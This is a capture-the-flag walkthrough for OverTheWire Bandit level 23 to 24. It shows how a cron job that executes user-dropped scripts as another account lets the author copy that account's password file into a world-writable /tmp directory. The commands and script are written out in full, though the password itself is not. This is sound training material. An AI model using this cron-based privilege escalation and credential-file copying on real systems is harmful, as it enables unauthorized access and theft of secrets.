# Level 23 → Level 24

## 1. Objective

The goal of this level is to retrieve the password for the `bandit24` user.

A scheduled cron job runs a script as `bandit24`. This script checks a specific directory for files, executes eligible scripts owned by `bandit23`, and deletes the files afterward.

The objective is to understand this mechanism and use it to execute a custom script that copies the `bandit24` password into a location accessible to `bandit23`.

## 2. Initial Analysis

After connecting to the server as `bandit23`, I navigated to `/etc/cron.d/` and inspected the available cron job configuration files.

I identified `cronjob_bandit24` and inspected its configuration to determine which script was executed and under which user account.

I then examined `/usr/bin/cronjob_bandit24.sh` to understand how it processes files inside `/var/spool/bandit24/foo`.

The script showed that files owned by `bandit23` and recognized as regular files are executed by the cron job. After processing each entry, the script removes it.

I also attempted to list the contents of `/var/spool/bandit24/foo`, but access was denied. Therefore, I created my own script in a temporary directory and copied it into the directory monitored by the cron job.

## 3. Approach

The solution involved the following steps:

1. Inspect the cron configuration and the script executed by the scheduled job.
2. Create a temporary directory under `/tmp/` to store my custom script and its output.
3. Set the directory permissions to `777` so that the script executed as `bandit24` could write the password file there.
4. Create a Bash script that reads `/etc/bandit_pass/bandit24` and redirects its contents into a file inside the temporary directory.
5. Copy the script into `/var/spool/bandit24/foo/`.
6. Wait for the cron job to execute the script.
7. Read the resulting password file from the temporary directory.

The cron job automatically executes the submitted script because it is owned by `bandit23`. It then deletes the submitted script, while the password file created in the separate temporary directory remains available.

## 4. Commands and Technical Explanation

### 4.1. Connecting to the server

```bash
ssh -p 2220 bandit23@bandit.labs.overthewire.org
```

- `ssh`: Starts a Secure Shell connection.
- `-p 2220`: Specifies port `2220`.
- `bandit23@bandit.labs.overthewire.org`: Specifies the username and remote server.

### 4.2. Navigating to the cron configuration directory

```bash
cd /etc/cron.d
```

- `cd`: Changes the current working directory.
- `/etc/cron.d`: Directory containing cron job configuration files.

### 4.3. Listing the cron configuration files

```bash
ls
```

Lists the files in the current directory.

Among the listed files, I identified `cronjob_bandit24`.

### 4.4. Inspecting the cron job configuration

```bash
cat cronjob_bandit24
```

- `cat`: Displays the contents of a file.
- `cronjob_bandit24`: The configuration file being inspected.

The file contained:

```bash
@reboot bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
```

Technical explanation:

- `@reboot`: Executes the command when the system starts.
- `* * * * *`: Specifies execution every minute.
- `bandit24`: The user account under which the script runs.
- `/usr/bin/cronjob_bandit24.sh`: Path to the scheduled script.
- `&>`: Redirects both standard output (`stdout`) and standard error (`stderr`).
- `/dev/null`: Discards the redirected output.

### 4.5. Navigating to the script directory

```bash
cd /usr/bin/
```

- `cd`: Changes the current working directory.
- `/usr/bin/`: Directory containing executable programs and scripts.

### 4.6. Inspecting the scheduled Bash script

```bash
cat /usr/bin/cronjob_bandit24.sh
```

The script contained:

```bash
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```

Technical explanation:

- `#!/bin/bash`: Specifies Bash as the script interpreter.
- `shopt -s nullglob`: Enables the `nullglob` shell option. Unmatched wildcard patterns expand to nothing instead of remaining unchanged.
- `myname=$(whoami)`: Stores the username of the account executing the script in the `myname` variable.
- `cd /var/spool/"$myname"/foo || exit`: Changes to the directory associated with the current user. If the directory change fails, the script exits.
- `echo`: Displays a message indicating that the script is processing the directory.
- `for i in * .*; do`: Iterates over visible and hidden directory entries.
- `if [ "$i" != "." ] && [ "$i" != ".." ]; then`: Excludes the current directory (`.`) and parent directory (`..`).
- `stat --format "%U" "./$i"`: Retrieves the username of the owner of the current entry.
  - `--format "%U"`: Displays the file owner's username.
- `if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then`: Checks whether the entry is owned by `bandit23` and is a regular file.
- `timeout -s 9 60 "./$i"`: Executes the file with a maximum execution time of 60 seconds.
  - `-s 9`: Sends signal 9 (`SIGKILL`) if the timeout is reached.
  - `60`: Maximum execution time in seconds.
- `rm -rf "./$i"`: Removes the processed entry.
  - `-r`: Recursively removes directories and their contents.
  - `-f`: Forces removal without prompting for confirmation.

The important behavior is that eligible scripts owned by `bandit23` are executed with the permissions of the `bandit24` account, because the cron job itself runs as `bandit24`.

After processing each entry, the cron script deletes it.

### 4.7. Attempting to list the monitored directory

```bash
ls
```

While located in `/var/spool/bandit24/foo`, I attempted to list its contents.

The command returned:

```text
ls: cannot open directory '.': Permission denied
```

This indicated that `bandit23` did not have permission to list the directory contents.

### 4.8. Creating a temporary working directory

```bash
mkdir /tmp/prova1
```

- `mkdir`: Creates a directory.
- `/tmp/prova1`: Path of the new directory.

I used this directory to store the custom script and the password file that would be generated by it.

### 4.9. Changing the directory permissions

```bash
chmod 777 /tmp/prova1
```

- `chmod`: Changes file or directory permissions.
- `777`: Grants read, write, and execute permissions to the owner, group, and other users.

The permissions allow the script running as `bandit24` to create the password file inside this directory.

For directories, the execute permission also allows users to access entries inside the directory when they know their names.

### 4.10. Creating the custom Bash script

```bash
vim script.sh
```

- `vim`: Opens the Vim text editor.
- `script.sh`: Name of the file being created.

I wrote the following script:

```bash
#!/bin/bash
echo "Copying passwordfile /etc/bandit_pass/bandit24 to /tmp/prova1"
cat /etc/bandit_pass/bandit24 > /tmp/prova1/password
```

Technical explanation:

- `#!/bin/bash`: Specifies Bash as the interpreter.
- `echo`: Displays a message indicating the source and destination.
- `cat /etc/bandit_pass/bandit24`: Reads the password file belonging to `bandit24`.
- `>`: Redirects the output into the destination file.
- `/tmp/prova1/password`: Destination file where the password is stored.

When executed by the cron job, the script reads the protected password file using the permissions of `bandit24` and writes its contents into the temporary directory.

### 4.11. Verifying the custom script

```bash
cat script.sh
```

Displays the contents of the script to verify that it was written correctly.

### 4.12. Copying the script into the monitored directory

```bash
cp script.sh /var/spool/bandit24/foo/myscript.sh
```

- `cp`: Copies a file.
- `script.sh`: Source file.
- `/var/spool/bandit24/foo/myscript.sh`: Destination path and filename.

The copied file is placed inside the directory monitored by the cron job.

Since the file is owned by `bandit23` and is a regular file, it satisfies the conditions checked by the scheduled script.

### 4.13. Verifying the copied script

```bash
cat /var/spool/bandit24/foo/myscript.sh
```

This command displays the copied script to verify that its contents match the original.

### 4.14. Checking the monitored directory again

```bash
cat /var/spool/bandit24/foo/myscript.sh
```

When I attempted to access the copied script again, the command returned:

```text
cat: /var/spool/bandit24/foo/myscript.sh: No such file or directory
```

This happened because the cron job had already processed and deleted the script.

Its disappearance indicates that the scheduled script had processed the submitted file.

### 4.15. Checking the temporary working directory

```bash
ls
```

I returned to `/tmp/prova1` and listed its contents.

The directory contained:

```text
password  script.sh
```

The presence of `password` indicates that the custom script had successfully executed and created the output file.

### 4.16. Reading the password file

```bash
cat password
```

- `cat`: Displays the contents of a file.
- `password`: The file created by the custom script.

The command displayed the password for `bandit24`.

## 5. Results

The password for `bandit24` was successfully retrieved.

The cron job executed the custom script because it was placed in the monitored directory and owned by `bandit23`.

The script then read the protected password file using the permissions of `bandit24` and copied its contents into `/tmp/prova1/password`, which could be accessed by `bandit23`.
